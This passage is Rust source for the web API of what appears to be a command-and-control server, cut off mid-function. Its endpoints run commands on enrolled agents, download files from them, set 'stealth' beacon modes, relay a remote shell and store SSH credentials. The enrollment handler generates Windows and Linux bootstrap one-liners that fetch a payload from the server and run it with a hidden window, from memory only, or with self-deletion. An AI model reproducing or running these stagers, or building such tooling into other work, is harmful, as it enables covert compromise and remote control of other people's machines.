
use std::sync::Arc;

use axum::extract::ws::{Message, WebSocket, WebSocketUpgrade};
use axum::extract::{Path, Query, State};
use axum::http::{header, HeaderMap, StatusCode};
use axum::response::{IntoResponse, Response};
use axum::routing::{delete, get, post};
use axum::{Json, Router};
use nyx_download::DownloadParams;
use futures_util::{SinkExt, StreamExt};
use serde::Deserialize;
use serde_json::{json, Value};
use tokio::sync::mpsc;

use crate::AppState;

fn unauthorized(message: &str) -> Response {
    (StatusCode::UNAUTHORIZED, Json(json!({ "error": message }))).into_response()
}

fn bad_request(message: &str) -> Response {
    (StatusCode::BAD_REQUEST, Json(json!({ "error": message }))).into_response()
}

fn not_found(message: &str) -> Response {
    (StatusCode::NOT_FOUND, Json(json!({ "error": message }))).into_response()
}

fn authorized(state: &AppState, headers: &HeaderMap) -> bool {
    let expected = state.ui_token.lock().expect("ui token").clone();
    let Some(expected) = expected else {
        return false;
    };
    headers
        .get(header::AUTHORIZATION)
        .and_then(|value| value.to_str().ok())
        .map(|value| value == format!("Bearer {expected}"))
        .unwrap_or(false)
}

fn guard(state: &AppState, headers: &HeaderMap) -> Option<Response> {
    if state.ui_token.lock().expect("ui token").is_none() {
        return Some(unauthorized(
            "api disabled: start the server with --ui-token",
        ));
    }
    if !authorized(state, headers) {
        return Some(unauthorized("bad token"));
    }
    None
}

fn agent_value(state: &AppState, agent: &nyx_registry::Agent) -> Value {
    let (beacon_mode, beacon_secs) = state.provision.beacon(&agent.id);
    let settings = state.poll.lock().expect("poll settings").clone();
    let section = state
        .registry
        .schedule(
            &agent.id,
            settings.interval_ms(),
            settings.sections,
            settings.min_next_ms,
        )
        .1;
    json!({
        "id": agent.id,
        "host": agent.host,
        "user": agent.user,
        "os": agent.os,
        "tags": agent.tags,
        "transport": agent.transport.as_str(),
        "protocol": state.provision.protocol(&agent.id),
        "online": !state.registry.is_agent_offline(&agent.id),
        "beacon": state.registry.beacon_recent(&agent.id),
        "beaconMode": beacon_mode,
        "beaconSecs": beacon_secs,
        "section": section,
    })
}

async fn health(State(state): State<Arc<AppState>>, headers: HeaderMap) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let poll_rps = state.poll_window.lock().expect("poll window").1;
    let attaches = state.attaches.lock().expect("attaches").len();
    Json(json!({
        "ok": true,
        "agents": state.registry.list_agents().len(),
        "downloads": state.downloads.list().len(),
        "pollRps": poll_rps,
        "attaches": attaches,
    }))
    .into_response()
}

async fn agents(State(state): State<Arc<AppState>>, headers: HeaderMap) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let items: Vec<Value> = state
        .registry
        .list_agents()
        .iter()
        .map(|agent| agent_value(&state, agent))
        .collect();
    Json(json!({ "agents": items })).into_response()
}

#[derive(Deserialize)]
struct RunRequest {
    cmd: String,
    #[serde(default)]
    timeout_ms: Option<u64>,
}

async fn run_agent(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    headers: HeaderMap,
    Json(request): Json<RunRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    if state.registry.get_agent(&agent_id).is_none() {
        return not_found("no such agent");
    }
    let task = state.registry.create_task(
        &agent_id,
        &request.cmd,
        None,
        request.timeout_ms.unwrap_or(300_000),
    );
    state.registry.enqueue(&agent_id, task.id);
    state.registry.push_task(&agent_id, task.id);
    tracing::debug!(agent = %agent_id, cmd = %request.cmd, "command (api)");
    Json(json!({ "task": task.id, "agent": agent_id })).into_response()
}

async fn task(
    State(state): State<Arc<AppState>>,
    Path(task_id): Path<u64>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    match state.registry.get_task(task_id) {
        Some(task) => Json(json!({
            "task": task.id,
            "agent": task.agent_id,
            "cmd": task.cmd,
            "state": task.state.as_str(),
            "exitCode": task.exit_code,
            "output": task.output,
        }))
        .into_response(),
        None => not_found("no such task"),
    }
}

#[derive(Deserialize)]
struct BatchRequest {
    cmd: String,
    #[serde(default)]
    target: Option<String>,
    #[serde(default)]
    tag: Option<String>,
}

async fn batch(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(request): Json<BatchRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let target = request
        .target
        .or(request.tag)
        .unwrap_or_else(|| "all".to_string());
    let ids: Vec<String> = state
        .registry
        .list_agents()
        .into_iter()
        .filter(|agent| match target.as_str() {
            "all" | "" => true,
            "untagged" => agent.tags.is_empty(),
            tag => agent.tags.iter().any(|value| value == tag),
        })
        .map(|agent| agent.id)
        .collect();
    if ids.is_empty() {
        return Json(json!({ "batch": Value::Null, "agents": 0 })).into_response();
    }
    tracing::debug!(target = %target, agents = ids.len(), cmd = %request.cmd, "command (api batch)");
    let batch = state.registry.create_batch(&ids, &request.cmd, 300_000);
    Json(json!({ "batch": batch.id, "agents": ids.len() })).into_response()
}

async fn batch_summary(
    State(state): State<Arc<AppState>>,
    Path(batch_id): Path<u64>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let rows: Vec<Value> = state
        .registry
        .batch_summary(batch_id)
        .into_iter()
        .map(|row| {
            json!({
                "agent": row.agent_id,
                "state": row.state.as_str(),
                "exitCode": row.exit_code,
                "output": row.output,
            })
        })
        .collect();
    Json(json!({ "batch": batch_id, "rows": rows })).into_response()
}

// -- Agentless devices --------------------------------------------------

pub(crate) fn device_value(device: &nyx_registry::Device) -> Value {
    json!({
        "id": device.id,
        "host": device.host,
        "port": device.port,
        "user": device.user,
        "method": device.method,
        "tags": device.tags,
        "status": device.status.as_str(),
        "lastError": device.last_error,
        "lastChecked": device.last_checked,
    })
}

#[derive(Deserialize)]
#[serde(tag = "type", rename_all = "snake_case")]
pub(crate) enum AuthRequest {
    Password {
        password: String,
    },
    PrivateKey {
        #[serde(rename = "keyPem")]
        key_pem: String,
        #[serde(default)]
        passphrase: Option<String>,
    },
}

impl From<AuthRequest> for nyx_connect::Auth {
    fn from(value: AuthRequest) -> Self {
        match value {
            AuthRequest::Password { password } => nyx_connect::Auth::Password { password },
            AuthRequest::PrivateKey { key_pem, passphrase } => {
                nyx_connect::Auth::PrivateKey { key_pem, passphrase }
            }
        }
    }
}

fn default_ssh_port() -> u16 {
    22
}

fn default_method() -> String {
    "ssh".to_string()
}

#[derive(Deserialize)]
pub(crate) struct AddDeviceRequest {
    id: String,
    host: String,
    #[serde(default = "default_ssh_port")]
    port: u16,
    user: String,
    #[serde(default = "default_method")]
    method: String,
    #[serde(default)]
    tags: Vec<String>,
    auth: AuthRequest,
}

/// Add (or replace) an agentless device and immediately try to connect to
/// it, so the caller learns right away whether it is reachable. Shared by
/// the REST endpoint and the admin-channel command.
pub(crate) async fn add_device_internal(
    state: &Arc<AppState>,
    request: AddDeviceRequest,
) -> Result<Value, String> {
    if request.id.trim().is_empty() {
        return Err("missing id".to_string());
    }
    let Some(method) = nyx_connect::Method::parse(&request.method) else {
        return Err("unknown connection method".to_string());
    };
    let auth: nyx_connect::Auth = request.auth.into();
    let sealed = crate::crypto::seal_auth(&state.device_key, &auth)
        .map_err(|error| format!("encrypt: {error}"))?;
    state
        .device_store
        .put(
            &request.id,
            &request.host,
            request.port,
            &request.user,
            method.as_str(),
            &request.tags,
            &sealed,
        )
        .map_err(|error| format!("store: {error}"))?;
    state.registry.upsert_device(nyx_registry::Device {
        id: request.id.clone(),
        host: request.host.clone(),
        port: request.port,
        user: request.user.clone(),
        method: method.as_str().to_string(),
        tags: request.tags.clone(),
        status: nyx_registry::DeviceStatus::Unknown,
        last_error: None,
        last_checked: 0,
    });

    let target = nyx_connect::Target {
        host: request.host,
        port: request.port,
        user: request.user,
        auth,
    };
    let connector = nyx_connect::connector(method, target);
    let device = match connector.check().await {
        Ok(()) => state
            .registry
            .set_device_status(&request.id, nyx_registry::DeviceStatus::Connectable, None),
        Err(error) => state.registry.set_device_status(
            &request.id,
            nyx_registry::DeviceStatus::Unreachable,
            Some(error),
        ),
    };
    Ok(device_value(&device.expect("just upserted")))
}

/// Add (or replace) an agentless device and immediately try to connect to
/// it, so the caller learns right away whether it is reachable.
async fn add_device(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(request): Json<AddDeviceRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    match add_device_internal(&state, request).await {
        Ok(device) => Json(device).into_response(),
        Err(error) => bad_request(&error),
    }
}

async fn list_devices(State(state): State<Arc<AppState>>, headers: HeaderMap) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let items: Vec<Value> = state
        .registry
        .list_devices()
        .iter()
        .map(device_value)
        .collect();
    Json(json!({ "devices": items })).into_response()
}

/// Re-check connectivity for a device already on file, using its stored
/// (encrypted) credentials. Shared by the REST endpoint and the admin-channel
/// command.
pub(crate) async fn test_device_internal(
    state: &Arc<AppState>,
    device_id: &str,
) -> Result<Value, String> {
    let Some(stored) = state.device_store.get(device_id) else {
        return Err("no such device".to_string());
    };
    let target = stored
        .target(&state.device_key)
        .map_err(|error| format!("credentials: {error}"))?;
    let method = nyx_connect::Method::parse(&stored.method).unwrap_or(nyx_connect::Method::Ssh);
    let connector = nyx_connect::connector(method, target);
    let device = match connector.check().await {
        Ok(()) => {
            state
                .registry
                .set_device_status(device_id, nyx_registry::DeviceStatus::Connectable, None)
        }
        Err(error) => state.registry.set_device_status(
            device_id,
            nyx_registry::DeviceStatus::Unreachable,
            Some(error),
        ),
    };
    device.map(|device| device_value(&device)).ok_or_else(|| "no such device".to_string())
}

async fn test_device(
    State(state): State<Arc<AppState>>,
    Path(device_id): Path<String>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    match test_device_internal(&state, &device_id).await {
        Ok(device) => Json(device).into_response(),
        Err(error) => not_found(&error),
    }
}

async fn remove_device(
    State(state): State<Arc<AppState>>,
    Path(device_id): Path<String>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let _ = state.device_store.remove(&device_id);
    state.registry.remove_device(&device_id);
    Json(json!({ "removed": device_id })).into_response()
}

// -- Agent logs -----------------------------------------------------------

async fn agent_logs(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let lines: Vec<Value> = state
        .registry
        .agent_logs(&agent_id)
        .into_iter()
        .map(|line| json!({ "ts": line.ts, "level": line.level, "message": line.message }))
        .collect();
    Json(json!({ "agent": agent_id, "lines": lines })).into_response()
}

// -- Playbooks --------------------------------------------------------------

#[derive(Deserialize)]
struct RunPlaybookRequest {
    yaml: String,
}

async fn run_playbook(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(request): Json<RunPlaybookRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    match crate::playbook::start(&state, &request.yaml) {
        Ok(run) => Json(run.snapshot()).into_response(),
        Err(error) => bad_request(&error),
    }
}

async fn playbook_run(
    State(state): State<Arc<AppState>>,
    Path(run_id): Path<u64>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    match crate::playbook::get(&state, run_id) {
        Some(run) => Json(run.snapshot()).into_response(),
        None => not_found("no such playbook run"),
    }
}

/// Live status for a playbook run as Server-Sent Events: one JSON snapshot
/// right away, then one more every time a cell changes.
async fn playbook_stream(
    State(state): State<Arc<AppState>>,
    Path(run_id): Path<u64>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let Some(run) = crate::playbook::get(&state, run_id) else {
        return not_found("no such playbook run");
    };
    let initial = run.snapshot();
    let rx = run.subscribe();
    let updates = tokio_stream::wrappers::BroadcastStream::new(rx).filter_map(|item| async move {
        match item {
            Ok(value) => Some(Ok::<_, std::convert::Infallible>(
                axum::response::sse::Event::default()
                    .json_data(value)
                    .unwrap_or_else(|_| axum::response::sse::Event::default()),
            )),
            Err(_lagged) => None,
        }
    });
    let initial_event = futures_util::stream::once(async move {
        Ok::<_, std::convert::Infallible>(
            axum::response::sse::Event::default()
                .json_data(initial)
                .unwrap_or_else(|_| axum::response::sse::Event::default()),
        )
    });
    axum::response::sse::Sse::new(initial_event.chain(updates)).into_response()
}

async fn downloads(State(state): State<Arc<AppState>>, headers: HeaderMap) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let items: Vec<Value> = state
        .downloads
        .list()
        .into_iter()
        .map(|info| info.to_value())
        .collect();
    Json(json!({ "downloads": items })).into_response()
}

#[derive(Deserialize)]
struct DownloadRequest {
    agent: String,
    path: String,
    #[serde(flatten)]
    params: Value,
}

async fn download_start(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(request): Json<DownloadRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    if state.registry.get_agent(&request.agent).is_none() {
        return not_found("no such agent");
    }
    let params = DownloadParams::from_value(&request.params);
    let info = crate::downloads::request(&state, &request.agent, &request.path, params);
    Json(info.to_value()).into_response()
}

async fn download_status(
    State(state): State<Arc<AppState>>,
    Path(id): Path<u64>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    match state.downloads.get(id) {
        Some(info) => Json(info.to_value()).into_response(),
        None => not_found("no such download"),
    }
}

async fn provisioning(State(state): State<Arc<AppState>>, headers: HeaderMap) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let items: Vec<Value> = state
        .provision
        .list()
        .into_iter()
        .map(|row| {
            json!({
                "agent": row.id,
                "transport": row.transport,
                "configured": row.config.is_some(),
                "updatedAt": row.updated_at,
            })
        })
        .collect();
    Json(json!({ "agents": items })).into_response()
}

#[derive(Deserialize)]
struct ReconfigureRequest {
    transport: String,
}

async fn reconfigure(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    headers: HeaderMap,
    Json(request): Json<ReconfigureRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let previous = state.provision.get(&agent_id).and_then(|row| row.config);
    match crate::gateway::set_transport(&state.provision, &agent_id, &request.transport) {
        Ok(()) => {
            if let Some(normalized) = crate::provision::normalize_transport(&request.transport) {
                state
                    .registry
                    .set_transport(&agent_id, nyx_registry::Transport::parse(normalized));
                state.registry.touch_agent(&agent_id);
            }
            let pushed = crate::admin::push_reconfigure(
                &state,
                &agent_id,
                &request.transport,
                previous.as_ref(),
            );
            let transport = state
                .provision
                .get(&agent_id)
                .map(|row| row.transport)
                .unwrap_or_else(|| request.transport.clone());
            // The server may have fallen back to a transport it actually
            // serves (e.g. dns/tcp in --tcp-only or without a listener); keep
            // the visible transport in sync with what was really saved.
            state
                .registry
                .set_transport(&agent_id, nyx_registry::Transport::parse(&transport));
            state.registry.touch_agent(&agent_id);
            Json(json!({
                "agent": agent_id,
                "requested": request.transport,
                "transport": transport,
                "pushed": pushed,
            }))
            .into_response()
        }
        Err(error) => bad_request(&error),
    }
}

async fn topics(State(state): State<Arc<AppState>>, headers: HeaderMap) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let items: Vec<Value> = state
        .broker
        .topics()
        .into_iter()
        .map(|row| {
            json!({
                "topic": row.topic,
                "messages": row.messages,
                "latest": row.latest_seq,
                "subscribers": row.subscribers,
            })
        })
        .collect();
    Json(json!({ "topics": items })).into_response()
}

#[derive(Deserialize)]
struct PublishRequest {
    #[serde(default)]
    cmd: Option<String>,
    #[serde(default)]
    payload: Option<Value>,
}

async fn publish_topic(
    State(state): State<Arc<AppState>>,
    Path(topic): Path<String>,
    headers: HeaderMap,
    Json(request): Json<PublishRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let payload = match (request.cmd, request.payload) {
        (Some(cmd), _) => json!({ "cmd": cmd }).to_string(),
        (None, Some(value)) => value.to_string(),
        (None, None) => return bad_request("cmd or payload required"),
    };
    match state.publish_message(&topic, &payload) {
        Ok(message) => Json(json!({
            "topic": message.topic,
            "seq": message.seq,
            "id": message.id,
        }))
        .into_response(),
        Err(error) => bad_request(&error),
    }
}

async fn topic_messages(
    State(state): State<Arc<AppState>>,
    Path(topic): Path<String>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let rows: Vec<Value> = state
        .broker
        .history(&topic, 50)
        .into_iter()
        .map(|(message, acks)| {
            json!({
                "seq": message.seq,
                "id": message.id,
                "payload": message.payload,
                "createdAt": message.created_at,
                "acks": acks
                    .into_iter()
                    .map(|(agent, result)| json!({ "agent": agent, "result": result }))
                    .collect::<Vec<Value>>(),
            })
        })
        .collect();
    Json(json!({ "topic": topic, "messages": rows })).into_response()
}

#[derive(Deserialize)]
struct SubscribeRequest {
    topic: String,
}

async fn subscribe_agent(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    headers: HeaderMap,
    Json(request): Json<SubscribeRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    match state.broker.subscribe(&agent_id, &request.topic) {
        Ok(()) => {
            state.registry.wake(&agent_id);
            Json(json!({ "agent": agent_id, "topic": request.topic, "subscribed": true }))
                .into_response()
        }
        Err(error) => bad_request(&error),
    }
}

async fn agent_subscriptions(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let topics = state.broker.subscriptions(&agent_id);
    Json(json!({ "agent": agent_id, "topics": topics })).into_response()
}

#[derive(Deserialize, Default)]
struct EnrollRequest {
    #[serde(default)]
    ttl: Option<u64>,
    #[serde(default)]
    uses: Option<u32>,
}

async fn create_enrollment(
    State(state): State<Arc<AppState>>,
    headers: HeaderMap,
    Json(request): Json<EnrollRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let ttl = request
        .ttl
        .unwrap_or_else(|| state.enroll_ttl.load(std::sync::atomic::Ordering::Relaxed));
    let uses = request.uses.or(Some(1)).filter(|uses| *uses > 0);
    match state
        .sessions
        .create_enrollment(std::time::Duration::from_secs(ttl), uses)
    {
        Ok(token) => {
            tracing::info!(ttl, uses = ?uses, "enrollment token created (api)");
            let host = state.public_host.lock().expect("public host").clone();
            let port = state
                .gateway_port
                .load(std::sync::atomic::Ordering::Relaxed);
            let binary = if cfg!(windows) {
                "nyx-agent.exe"
            } else {
                "nyx-agent"
            };
            let gateway = format!("{host}:{port}");
            let pubkey = state.noise_keys.public_hex();
            let command =
                format!("{binary} --gateway {gateway} --enroll {token} --server-pubkey {pubkey}");
            let http_port = state
                .gateway_config
                .lock()
                .expect("gateway config")
                .as_ref()
                .map(|config| config.http_port)
                .unwrap_or(8080);
            let stage = format!("http://{host}:{http_port}/stage/{token}");
            let windows = format!(
                "powershell -nop -w hidden -c \"$env:NYX_FILELESS='1';$u='{stage}';$d=Join-Path $env:TEMP ('c'+[guid]::NewGuid().ToString('N')+'.exe');Invoke-WebRequest $u -OutFile $d -UseBasicParsing;Unblock-File -LiteralPath $d;Start-Process -FilePath $d -ArgumentList '--gateway','{gateway}','--enroll','{token}','--server-pubkey','{pubkey}','--self-delete' -WorkingDirectory $env:TEMP -WindowStyle Hidden\""
            );
            let linux = format!(
                "python3 -c \"import os,urllib.request;d=urllib.request.urlopen('{stage}').read();fd=os.memfd_create('nyx');os.write(fd,d);os.set_inheritable(fd,True);os.environ['NYX_FILELESS']='1';os.execve('/proc/self/fd/%d'%fd,['nyx-agent','--gateway','{gateway}','--enroll','{token}','--server-pubkey','{pubkey}'],os.environ)\""
            );
            Json(json!({
                "token": token,
                "ttl": ttl,
                "uses": uses,
                "gateway": gateway,
                "serverPubkey": pubkey,
                "command": command,
                "stageUrl": stage,
                "bootstrapWindows": windows,
                "bootstrapLinux": linux,
            }))
            .into_response()
        }
        Err(error) => bad_request(&error),
    }
}

async fn list_sessions(State(state): State<Arc<AppState>>, headers: HeaderMap) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let sessions: Vec<Value> = state
        .sessions
        .list()
        .into_iter()
        .map(|session| {
            json!({
                "agent": session.agent,
                "machine": session.machine,
                "expiresAt": session.expires_at,
            })
        })
        .collect();
    Json(json!({ "sessions": sessions })).into_response()
}

async fn mesh_view(State(state): State<Arc<AppState>>, headers: HeaderMap) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let mesh = state.mesh.lock().expect("mesh").clone();
    match mesh {
        Some(mesh) => {
            Json(crate::mesh::snapshot_value(&mesh, &state.registry, &state)).into_response()
        }
        None => Json(json!({
            "node": Value::Null,
            "agents": [],
            "peers": [],
            "enabled": false,
        }))
        .into_response(),
    }
}

#[derive(Deserialize)]
struct MeshRunRequest {
    agent: String,
    cmd: String,
}

async fn mesh_run(
    State(state): State<Arc<AppState>>,
    Path(node): Path<String>,
    headers: HeaderMap,
    Json(request): Json<MeshRunRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let mesh = state.mesh.lock().expect("mesh").clone();
    let Some(mesh) = mesh else {
        return bad_request("mesh disabled");
    };
    if node == mesh.local_node() {
        if state.registry.get_agent(&request.agent).is_none() {
            return not_found("no such agent");
        }
        let task = state
            .registry
            .create_task(&request.agent, &request.cmd, None, 300_000);
        state.registry.enqueue(&request.agent, task.id);
        state.registry.push_task(&request.agent, task.id);
        return Json(json!({ "node": node, "task": task.id })).into_response();
    }
    match mesh.command(&node, &request.agent, &request.cmd).await {
        Ok(task) => Json(json!({ "node": node, "task": task })).into_response(),
        Err(error) => bad_request(&error),
    }
}

async fn mesh_task(
    State(state): State<Arc<AppState>>,
    Path((node, task)): Path<(String, u64)>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let mesh = state.mesh.lock().expect("mesh").clone();
    let Some(mesh) = mesh else {
        return bad_request("mesh disabled");
    };
    if node == mesh.local_node() {
        return match state.registry.get_task(task) {
            Some(task) => Json(json!({
                "task": task.id,
                "state": task.state.as_str(),
                "exitCode": task.exit_code,
                "output": task.output,
            }))
            .into_response(),
            None => not_found("no such task"),
        };
    }
    match mesh.task_status(&node, task).await {
        Ok(value) => Json(value).into_response(),
        Err(error) => bad_request(&error),
    }
}

async fn uninstall_agent(
    State(state): State<Arc<AppState>>,
    Path(agent): Path<String>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let known = state.uninstall_agent(&agent);
    Json(json!({ "agent": agent, "removed": known })).into_response()
}

async fn revoke_identity(
    State(state): State<Arc<AppState>>,
    Path(agent): Path<String>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let identity = state.identities.revoke(&agent);
    let session = state.sessions.revoke_agent(&agent);
    tracing::info!(agent = %agent, identity, session, "identity revoked (api)");
    Json(json!({
        "agent": agent,
        "revoked": identity || session,
        "identity": identity,
        "session": session,
    }))
    .into_response()
}

async fn list_identities(State(state): State<Arc<AppState>>, headers: HeaderMap) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let rows: Vec<Value> = state
        .identities
        .list()
        .into_iter()
        .map(|row| {
            json!({
                "agent": row.agent,
                "pubkey": nyx_noise::hex(&row.pubkey),
                "revoked": row.revoked,
                "registeredAt": row.registered_at,
            })
        })
        .collect();
    Json(json!({ "identities": rows })).into_response()
}

async fn revoke_session(
    State(state): State<Arc<AppState>>,
    Path(agent): Path<String>,
    headers: HeaderMap,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let revoked = state.sessions.revoke_agent(&agent);
    tracing::info!(agent = %agent, revoked, "session revoked (api)");
    Json(json!({ "agent": agent, "revoked": revoked })).into_response()
}

#[derive(Deserialize)]
struct BeaconRequest {
    mode: String,
    #[serde(default, alias = "intervalSec")]
    interval_secs: Option<u64>,
}

#[derive(Deserialize)]
struct ProtocolRequest {
    protocol: String,
}

async fn set_protocol(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    headers: HeaderMap,
    Json(request): Json<ProtocolRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let protocol = match request.protocol.trim().to_ascii_lowercase().as_str() {
        "nyx" | "binary" => "nyx",
        "json" => "json",
        _ => return bad_request("protocol must be nyx or json"),
    };
    if let Err(error) = state.provision.set_protocol(&agent_id, protocol) {
        return bad_request(&error);
    }
    let previous = state.provision.get(&agent_id).and_then(|row| row.config);
    // Keep the agent on whatever transport it is using right now; only the
    // wire protocol changes.
    let transport = state
        .provision
        .get(&agent_id)
        .map(|row| row.transport)
        .or_else(|| {
            state
                .registry
                .get_agent(&agent_id)
                .map(|agent| agent.transport.as_str().to_string())
        })
        .unwrap_or_else(|| "poll".to_string());
    let pushed = crate::admin::push_reconfigure(&state, &agent_id, &transport, previous.as_ref());
    tracing::info!(agent = %agent_id, protocol, pushed, "protocol configured");
    Json(json!({ "agent": agent_id, "protocol": protocol, "pushed": pushed })).into_response()
}

async fn set_beacon(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    headers: HeaderMap,
    Json(request): Json<BeaconRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let mode = match request.mode.trim().to_ascii_lowercase().as_str() {
        "periodic" => "periodic",
        "stealth" => "stealth",
        _ => return bad_request("mode must be periodic or stealth"),
    };
    let interval = request.interval_secs.unwrap_or(60).clamp(5, 86_400);
    if let Err(error) = state.provision.set_beacon(&agent_id, mode, interval) {
        return bad_request(&error);
    }
    let frame = json!({ "type": nyx_protocol::msg::BEACON, "mode": mode, "intervalSec": interval });
    if state.is_connected(&agent_id) {
        state.send_to_agent(&agent_id, &frame);
    } else {
        state.registry.enqueue_control(&agent_id, frame.to_string());
    }
    tracing::info!(agent = %agent_id, mode, interval, "beacon configured");
    Json(json!({ "agent": agent_id, "mode": mode, "intervalSec": interval })).into_response()
}

#[derive(Deserialize)]
struct TagsRequest {
    tags: Vec<String>,
}

async fn set_tags(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    headers: HeaderMap,
    Json(request): Json<TagsRequest>,
) -> Response {
    if let Some(response) = guard(&state, &headers) {
        return response;
    }
    let tags: Vec<String> = request
        .tags
        .into_iter()
        .map(|tag| tag.trim().to_lowercase())
        .filter(|tag| !tag.is_empty() && tag.len() <= 32)
        .collect::<std::collections::BTreeSet<_>>()
        .into_iter()
        .collect();
    if let Err(error) = state.provision.set_tags(&agent_id, &tags) {
        return bad_request(&error);
    }
    state.registry.set_tags(&agent_id, tags.clone());
    tracing::info!(agent = %agent_id, tags = ?tags, "agent tags updated");
    Json(json!({ "agent": agent_id, "tags": tags })).into_response()
}

#[derive(Deserialize)]
struct PtyQuery {
    token: Option<String>,
}

async fn pty_ws(
    ws: WebSocketUpgrade,
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    Query(query): Query<PtyQuery>,
    headers: HeaderMap,
) -> Response {
    let expected = state.ui_token.lock().expect("ui token").clone();
    let Some(expected) = expected else {
        return unauthorized("api disabled: start the server with --ui-token");
    };
    let from_header = headers
        .get(header::AUTHORIZATION)
        .and_then(|value| value.to_str().ok())
        .map(|value| value == format!("Bearer {expected}"))
        .unwrap_or(false);
    let from_query = query.token.as_deref() == Some(expected.as_str());
    if !from_header && !from_query {
        return unauthorized("bad token");
    }
    if state.registry.get_agent(&agent_id).is_none() {
        return not_found("no such agent");
    }
    match crate::attach::begin(&state, &agent_id) {
        Ok(false) => {
            let settings = state.poll.lock().expect("poll settings").clone();
            let timeout = std::time::Duration::from_millis(settings.interval_ms() * 2 + 1_000);
            if !crate::attach::wait_connected(&state, &agent_id, timeout).await {
                return bad_request("attach-timeout");
            }
        }
        Ok(true) => {}
        Err(error) => return bad_request(&error),
    }
    if !state.transport_supports_pty(&agent_id) {
        return bad_request("this transport has no pty; use the line console");
    }
    if !state.is_connected(&agent_id) {
        return bad_request("agent is not connected");
    }
    let state = state.clone();
    ws.on_upgrade(move |socket| bridge_pty(socket, state, agent_id))
}

async fn bridge_pty(socket: WebSocket, state: Arc<AppState>, agent_id: String) {
    let conn_id = state.next_conn_id();
    let (tx, mut rx) = mpsc::unbounded_channel::<Vec<u8>>();
    let (events, mut event_rx) = mpsc::unbounded_channel::<Value>();
    state.register_pty_admin(conn_id, tx, events);
    state.set_pty_agent(conn_id, Some(agent_id.clone()));
    state.send_to_agent(&agent_id, &json!({ "type": "pty-open" }));
    tracing::info!(agent = %agent_id, "operator opened the web terminal");
    let (mut sink, mut stream) = socket.split();
    loop {
        tokio::select! {
            output = rx.recv() => {
                match output {
                    Some(bytes) => {
                        if sink.send(Message::Binary(bytes.into())).await.is_err() {
                            break;
                        }
                    }
                    None => break,
                }
            }
            event = event_rx.recv() => {
                let Some(event) = event else { break };
                let kind = event.get("type").and_then(Value::as_str).unwrap_or("");
                if sink.send(Message::Text(event.to_string().into())).await.is_err() {
                    break;
                }
                if kind == "admin-pty-closed" {
                    break;
                }
            }
            message = stream.next() => {
                match message {
                    Some(Ok(Message::Binary(data))) => {
                        let encoded = nyx_protocol::b64_encode(&data);
                        state.send_to_agent(&agent_id, &json!({ "type": "pty-in", "data": encoded }));
                    }
                    Some(Ok(Message::Text(text))) => {
                        if let Ok(value) = serde_json::from_str::<Value>(&text) {
                            match value.get("type").and_then(Value::as_str) {
                                Some("resize") => {
                                    let cols = value.get("cols").and_then(Value::as_u64).unwrap_or(120) as u16;
